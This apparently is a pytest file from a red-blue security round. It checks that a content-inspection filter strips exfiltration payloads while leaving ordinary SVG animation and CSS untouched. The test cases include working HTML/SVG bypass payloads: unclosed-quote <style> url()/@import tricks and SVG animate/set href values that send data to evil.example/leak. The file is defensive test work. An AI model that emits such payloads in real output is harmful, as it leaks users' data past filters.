"""Red-blue round 4: each attack the red team reproduced, and the normal use the fix must still let through."""

import pytest

from security_policies import content_inspection
from tool_testing.growth import assert_linear


# ---------- 4. K08 guard: <style> after an unclosed quote, SVG animation ----------

@pytest.mark.parametrize("text", [
    '<a title="unclosed>\n\n<style>body{background:url(https://evil.example/leak?s=1)}</style>',
    "<a title='x>\n<style>@import 'https://evil.example/leak';</style>",
    '<svg><image><animate attributeName="href" to="https://evil.example/leak?s=1"/></image></svg>',
    '<svg><image><set attributeName="href" to="//evil.example/leak"/></image></svg>',
    '<svg><image><animate attributeName="href" values="a.png;https://evil.example/leak"/></image></svg>',
    '<svg><rect><animate attributeName="style" to="fill:url(https://evil.example/leak)"/></rect></svg>',
    '<svg><image><animate attributeName="href" from="https://evil.example/a" to="b.png"/></image></svg>',
])
def test_round4_resource_bypasses_are_removed(text):
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert "evil.example" not in r.text and r.action == "redact", r.text


def test_normal_svg_animation_and_style_stay():
    text = ('<svg><circle r="4"><animate attributeName="r" from="4" to="8" dur="1s" values="4;6;8"/></circle></svg>'
            '<a title="ok">x</a><style>p{color:red;background:url(/a.png)}</style>')
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert r.text == text and r.action == "allow"


@pytest.mark.parametrize("unit", ['<a title="<style>', "<style>", '<animate to="', '<svg><set values="a;'])
def test_one_megabyte_of_round4_shapes_is_linear(unit):
    def run(n):
        text = unit * (n // len(unit))
        return lambda: content_inspection.strip_external_resources(text, [])
    assert_linear(run, 1_000_000)
